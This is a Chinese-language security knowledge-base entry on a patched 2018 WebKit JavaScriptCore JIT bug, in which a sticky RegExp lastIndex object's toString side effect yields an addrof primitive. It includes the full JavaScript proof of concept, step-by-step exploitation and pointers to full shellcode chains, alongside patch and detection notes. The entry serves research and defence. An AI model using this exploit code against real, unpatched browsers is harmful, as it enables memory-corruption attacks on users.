---
id: binary-pwn-browser-webkit-jsc-regexp-lastindex-side-effect-addrof
title: WebKit JSC RegExp sticky lastIndex 副作用漏检查致 JIT 类型混淆 addrof：lastIndex 对象 toString 把 ArrayWithDouble 变 ArrayWithContiguous，DFG 仍按 double 返回 array[0] 泄露对象地址
type: scenario
domain: binary
path: binary/pwn/browser
technique: webkit-jsc-regexp-lastindex-side-effect-jit-type-confusion-addrof
tags:
- browser
- webkit
- jsc
- jit
- type-confusion
- addrof
- regexp
- lastindex
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1304
  verified_at: '2026-12-15T18:34:57+08:00'
  notes: 已对照原文（5 个 GIF 及抽取帧）核对：addrofInternal/AddrGetter 代码、/abc/y sticky 正则、regexLastIndex.toString 中 array[0]=val、leak 5.36780059573437e-310 解码 0x62d0000d4080、describe 输出对照、100000→10000 暖机只走 DFG（02 帧 DFG/FTL 编译耗时）、JSC_dumpSourceAtDFGTime 内联的 match 与 [Symbol.match]（03,04 帧）、hasObservableSideEffectsForRegExpMatch 与补丁 commit 7cf9d291 新增 isRegExpObject 与 typeof regexp.lastIndex !== "number"（05 帧，含 assertEq 3.544848058896260e-310）均与原文/截图一致。原文未给受影响版本区间（仅提补丁 commit），未设 affected_versions 正确；未提 CVE，cve 留空正确。无比赛名（LinusHenze/saelo 为研究者名，非赛事）。无 sources 字段，domain=binary 与 path=binary/pwn/browser 一致。dedup 复核与 dedup_review 一致：排除自身后仅 binary-pwn-browser-webkit-cve-2020-9802-arithnegate-cse-oob-jit-shellcode 为 related（不同漏洞/不同 sink），其余 new。
url: /docs/binary/pwn/browser/binary-pwn-browser-webkit-jsc-regexp-lastindex-side-effect-addrof/
draft: false
kb_aliases:
- WebKit RegExp addrof
- JSC addrof primitive
- sticky lastIndex toString 类型混淆
- RegExpMatchFast 副作用
- WebKit JIT addrof 泄露
- RegExp lastIndex 对象副作用
---

## 一句话结论

WebKit JavaScriptCore 的 DFG/FTL 把 `regexp[Symbol.match](str)` 以 `@regExpMatchFast` 内联前做了不完整的副作用检查（漏查 `regexp.lastIndex` 是否为 number）。把 sticky 正则（`/abc/y`）的 `reg.lastIndex` 设成带 `toString` 的普通对象，`toString` 里把 `array[0]` 从 double（13.37）改成对象（数组从 ArrayWithDouble 转为 ArrayWithContiguous）；JIT 仍按 double 数组读 `array[0]`，把对象指针的位模式当 double 返回（`5.36780059573437e-310` → `0x62d0000d4080`），成为 webkit exploit 的 addrof 原语。

## 原理

- **JSC 数组表示**：`ArrayWithDouble` 的元素是 double，`ArrayWithContiguous` 的元素是 JSValue 指针。向 double 数组写入对象会触发数组类型转换（可观测的副作用）。
- **内建 match 的 fast/slow 分流**：`String.prototype.match` / `RegExp.prototype[Symbol.match]` 是用 JS 写的内建（`builtins/StringPrototype.js`、`builtins/RegExpPrototype.js`），可被 JIT 内联：
  ```
  @overriddenName="[Symbol.match]"
  function match(strArg) {
    ...
    if (!@hasObservableSideEffectsForRegExpMatch(this))
        return @regExpMatchFast.@call(this, str);
    return @matchSlow(this, str);
  }
  ```
- **漏洞点**：`hasObservableSideEffectsForRegExpMatch` 漏了检查 `typeof regexp.lastIndex !== "number"`（补丁新增该行）。`/abc/y` 的 sticky 正则匹配时内部要读 `reg.lastIndex`；lastIndex 是对象时要 ToNumber → 调 `toString` → 执行攻击者的任意 JS 副作用。
- **JIT 为什么不知道**：`DFGAbstractInterpreterInlines.h` 的 switch 里 `RegExpTest` case 有 `clobberWorld()` 并注释 "accessing lastIndex is effectful if it's a global regexp"；但 `RegExpMatchFast` case 没做 `clobberWorld()`，优化后的代码不认为访问 lastIndex 有副作用，仍按 ArrayWithDouble 的假设直接读 `array[0]`，不重新检查数组 Map。
- **结果**：`toString` 把 array 改成 ArrayWithContiguous 后，JIT 代码仍把数组第一个槽当 double 返回 → 泄露对象的 64 位地址（addrof）。
- **补丁**（WebKit commit 7cf9d291，2018-11-15 Mark Lam）：`hasObservableSideEffectsForRegExpMatch` 增加 `if (!@isRegExpObject(regexp)) return true;` 与 `return typeof regexp.lastIndex !== "number";`。
- **JSC 调试环境变量（原文排错过程）**：`JSC_reportDFGCompileTimes=true` 显示 DFG/FTL 优化耗时；`JSC_dumpSourceAtDFGTime=true` 打印被优化/内联的函数源码。原文发现 100000 次暖机会走 DFG+FTL 两次优化而第一次失败，把循环降到 10000 次后只做 DFG 优化、一次成功。

## 触发条件

- 目标 WebKit/JSC 在该补丁（2018-11）之前；可执行 JS（Safari / jsc shell）。
- 正则带 `y`（sticky，或 `g` 影响 lastIndex 访问）使 fast path 需要读 `regexp.lastIndex`。
- `reg.lastIndex` 可以被设为非 number 的对象，其 `toString`/`valueOf` 可执行副作用（改数组元素）。
- 目标函数被 DFG/FTL JIT 优化（循环暖机），且内联到 `RegExpMatchFast`。

## 利用步骤

1. 构造目标函数 `AddrGetter(array)`：先 `array = getarray()`（取回闭包里的 `[13.37]`），`reg[Symbol.match](val === null)`（触发 JIT 内联的 match/RegExpMatchFast），最后 `return array[0]`。
2. 用循环（原文 100000，后改 10000）调用 `AddrGetter(array)` 强制 JIT 优化；函数内留一个 for 循环防止被内联。
3. 设置陷阱：`regexLastIndex = {}; regexLastIndex.toString = function() { array[0] = val; return "0"; }; reg.lastIndex = regexLastIndex;`
4. 调 `AddrGetter(array)` → 返回 double 形式地址；Python 解码：`hex(struct.unpack("Q", struct.pack("d", leak)))` → `0x62d0000d4080`。
5. 用 `describe(object)` 看 `Object: 0x... with butterfly ...` 的地址确认 `addrof(object)` 一致。
6. 外层包 `addrof(val)`：循环 100 次重试，`typeof result != "object" && result !== 13.37` 即成功（原文称 JIT 首次有时失败）。

## PoC

原文（LinusHenze WebKit-RegEx-Exploit 的 addrofInternal）：

```javascript
function addrofInternal(val) {
  var array = [13.37];
  var reg = /abc/y;

  function getarray() { return array; }

  var AddrGetter = function(array) {
    for (var i = 2; i < array.length; i++) {   // 防内联
      if (num % i === 0) { return false; }
    }
    array = getarray();
    reg[Symbol.match](val === null);
    return array[0];
  };

  // Force optimization（原文 100000，降到 10000 只走 DFG）
  for (var i = 0; i < 10000; ++i)
    AddrGetter(array);

  regexLastIndex = {};
  regexLastIndex.toString = function() {
    array[0] = val;
    return "0";
  };
  reg.lastIndex = regexLastIndex;

  return AddrGetter(array);
}
```

解码与验证：

```python
>>> leak = 5.36780059573437e-310
>>> import struct
>>> hex(struct.unpack("Q", struct.pack("d", leak)))
0x62d0000d4080
```

```javascript
// jsc 输出对照
Object: 0x62d0000d4080 with butterfly ...
5.36780059573437e-310
```

## 变体与关联

- 关联：同属 WebKit/JSC 的 JIT 类型混淆/数组 OOB 链（addrof→fakeobj→任意读写→WASM shellcode）见 `binary-pwn-browser-webkit-cve-2018-4441-shiftcount-arraystorage-oob-wasm-shellcode`、`binary-pwn-browser-webkit-cve-2020-9802-arithnegate-cse-oob-jit-shellcode`；JSC boxDouble NaN 混淆见 `binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx`。
- 变体：`lastIndex` 的 `valueOf` 同样可触发副作用；用 `global` 正则也可让 lastIndex 在 fast path 被访问；补丁前 `hasObservableSideEffectsForRegExpMatch` 对非 RegExp 对象的检查也缺。
- 边界：补丁后 `typeof regexp.lastIndex !== "number"` 为真就走 `matchSlow`，类型混淆不成立；未触发 JIT 内联时同样走慢路径；把暖机次数改小/大影响 DFG/FTL 阶段（FTL 可能不成功）。

## 检测与防御

- 更新 WebKit（含 commit 7cf9d291 的 hasObservableSideEffectsForRegExpMatch 修复）；对照补丁审计 JIT 内建路径的副作用检查（lastIndex 等属性访问）。
- 测试/分析可用 JSC_reportDFGCompileTimes / JSC_dumpSourceAtDFGTime 检查哪些函数被优化/内联。
- 检测：页面 JS 大量循环暖机 + `RegExp` sticky/global 的 lastIndex 设为对象（带 toString）是可疑特征。
